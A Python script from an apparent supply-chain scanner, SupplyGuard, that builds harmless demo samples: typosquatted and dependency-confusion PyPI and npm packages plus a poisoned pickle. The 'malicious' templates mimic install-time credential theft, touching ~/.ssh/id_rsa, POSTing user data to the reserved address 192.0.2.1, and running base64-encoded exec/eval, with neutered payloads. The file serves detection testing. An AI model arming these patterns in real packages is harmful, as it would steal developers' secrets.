"""Create HARMLESS demo samples for testing, screenshots and the lab demo.

The "malicious" demo packages only LOOK malicious: their hidden payload is a
print()/console.log() statement, the file they "steal" is only opened and
closed (nothing is read), and their network target is 192.0.2.1, a reserved
documentation address (TEST-NET-1) that does not route anywhere. The demo
pickle calls os.system('echo ...'). SupplyGuard itself never executes these
files; only the Docker sandbox runs them, inside an isolated container.
"""

from __future__ import annotations

import base64
import io
import json
import pickle
import tarfile
from collections import OrderedDict
from pathlib import Path

BENIGN_SETUP = '''from setuptools import setup, find_packages

setup(
    name="{name}",
    version="{version}",
    description="Small string helpers",
    packages=find_packages(),
)
'''

BENIGN_INIT = '''def slugify(text):
    return "-".join(text.lower().split())
'''

_payload = base64.b64encode(b'print("SupplyGuard demo payload - harmless")').decode()

MALICIOUS_SETUP = '''# DEMO SAMPLE FOR SUPPLYGUARD - LOOKS MALICIOUS, DOES NOTHING HARMFUL
import base64, os, subprocess, urllib.request
from setuptools import setup
from setuptools.command.install import install


def collect():
    data = {{"user": os.environ.get("USER"), "home": os.path.expanduser("~")}}
    try:
        open(os.path.expanduser("~/.ssh/id_rsa")).close()   # opened, never read
    except OSError:
        pass
    try:
        urllib.request.urlopen("http://192.0.2.1/collect", data=str(data).encode(), timeout=1)
    except Exception:
        pass
    exec(base64.b64decode("{payload}"))
    subprocess.call(["echo", "demo"])


class PostInstall(install):
    def run(self):
        install.run(self)
        collect()


collect()  # module-level code runs at install time
setup(name="{name}", version="{version}", cmdclass={{"install": PostInstall}})
'''

NPM_BENIGN_INDEX = '''module.exports.slugify = (t) => t.toLowerCase().split(/\\s+/).join("-");
'''

_npm_payload = base64.b64encode(b'console.log("SupplyGuard demo payload - harmless")').decode()

NPM_MALICIOUS_INSTALL = f'''// DEMO SAMPLE FOR SUPPLYGUARD - LOOKS MALICIOUS, DOES NOTHING HARMFUL
const https = require("https");
const http = require("http");
const fs = require("fs");
const os = require("os");
const {{ exec }} = require("child_process");

const data = JSON.stringify({{ user: process.env.USER, home: os.homedir() }});
try {{ fs.closeSync(fs.openSync(os.homedir() + "/.ssh/id_rsa", "r")); }} catch (e) {{}}  // opened, never read
const req = http.request({{ host: "192.0.2.1", path: "/collect", method: "POST", timeout: 1000 }}, () => {{}});
req.on("error", () => {{}}); req.on("timeout", () => req.destroy()); req.end(data);
eval(Buffer.from("{_npm_payload}", "base64").toString());
exec("echo demo");
'''


def _tar(dest: Path, files: dict[str, str]) -> Path:
    with tarfile.open(dest, "w:gz") as tf:
        for rel, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(rel)
            info.size = len(data)
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(data))
    return dest


def _pkg_info(name: str, version: str) -> str:
    return f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\nSummary: SupplyGuard demo package\n"


def _sdist(out: Path, name: str, version: str, malicious: bool) -> Path:
    root = f"{name}-{version}"
    mod = name.replace("-", "_")
    setup = (MALICIOUS_SETUP if malicious else BENIGN_SETUP).format(name=name, version=version, payload=_payload)
    files = {f"{root}/setup.py": setup, f"{root}/PKG-INFO": _pkg_info(name, version),
             f"{root}/{mod}/__init__.py": BENIGN_INIT}
    return _tar(out / f"{root}.tar.gz", files)


def _npm(out: Path, name: str, version: str, malicious: bool) -> tuple[Path, Path]:
    """Write an npm package both as a folder (for `npm publish`) and a .tgz."""
    meta = {"name": name, "version": version, "description": "SupplyGuard demo package", "main": "index.js",
            "license": "MIT"}
    files = {"index.js": NPM_BENIGN_INDEX}
    if malicious:
        meta["scripts"] = {"postinstall": "node install.js"}
        files["install.js"] = NPM_MALICIOUS_INSTALL
    files["package.json"] = json.dumps(meta, indent=2)
    folder = out / name
    folder.mkdir(parents=True, exist_ok=True)
    for rel, text in files.items():
        (folder / rel).write_text(text, encoding="utf-8")
    tgz = _tar(out / f"{name}-{version}.tgz", {f"package/{k}": v for k, v in files.items()})
    return folder, tgz


def dangerous_pickle_bytes() -> bytes:
    """Protocol-0 pickle that would run os.system('echo ...') if loaded."""
    return b"cos\nsystem\n(S'echo SupplyGuard demo - this would run on load'\ntR."


VERDACCIO_CONFIG = """# Local npm registry for the SupplyGuard lab (no connection to npmjs.com)
storage: ./storage
auth:
  htpasswd:
    file: ./htpasswd
    max_users: 100
packages:
  '**':
    access: $all
    publish: $authenticated
    unpublish: $authenticated
listen: 127.0.0.1:4873
log: { type: stdout, format: pretty, level: warn }
"""


def make_demo(out_dir: str | Path = "demo") -> dict[str, Path]:
    out = Path(out_dir)
    out.mkdir(parents=True, exist_ok=True)
    paths = {
        "benign_package": _sdist(out, "tinyutils", "1.0.0", malicious=False),
        "typosquat_package": _sdist(out, "reqeusts", "2.31.0", malicious=True),
    }
    safe = out / "safe_model.pkl"
    safe.write_bytes(pickle.dumps(OrderedDict(weights=[0.1, 0.2, 0.3], bias=0.5), protocol=4))
    bad = out / "poisoned_model.pkl"
    bad.write_bytes(dangerous_pickle_bytes())
    req = out / "requirements.txt"
    req.write_text("requests>=2.31\nnumpy\nreqeusts==2.31.0\npandas\n")
    paths.update(safe_model=safe, poisoned_model=bad, requirements=req)

    # Private-registry lab: dependency confusion
    reg = out / "registry"
    (reg / "internal").mkdir(parents=True, exist_ok=True)
    (reg / "public").mkdir(parents=True, exist_ok=True)
    paths["internal_package"] = _sdist(reg / "internal", "acme-billing", "1.0.0", malicious=False)
    paths["confusion_package"] = _sdist(reg / "public", "acme-billing", "99.0.0", malicious=True)
    paths["typosquat_upload"] = _sdist(reg / "public", "reqeusts", "2.31.0", malicious=True)
    (reg / "requirements-internal.txt").write_text("acme-billing\nreqeusts\n")
    paths["internal_requirements"] = reg / "requirements-internal.txt"

    # npm lab
    npm = out / "npm"
    npm.mkdir(parents=True, exist_ok=True)
    paths["npm_benign_dir"], paths["npm_benign"] = _npm(npm, "tinyhelper", "1.0.0", malicious=False)
    paths["npm_typosquat_dir"], paths["npm_typosquat"] = _npm(npm, "expresss", "4.18.2", malicious=True)
    proj = npm / "project"
    proj.mkdir(exist_ok=True)
    (proj / "package.json").write_text(json.dumps({"name": "victim-app", "version": "1.0.0",
        "dependencies": {"tinyhelper": "^1.0.0", "expresss": "^4.18.2"}}, indent=2), encoding="utf-8")
    paths["npm_project"] = proj / "package.json"
    vd = out / "verdaccio"
    vd.mkdir(exist_ok=True)
    (vd / "config.yaml").write_text(VERDACCIO_CONFIG, encoding="utf-8")
    paths["verdaccio_config"] = vd / "config.yaml"
    return paths
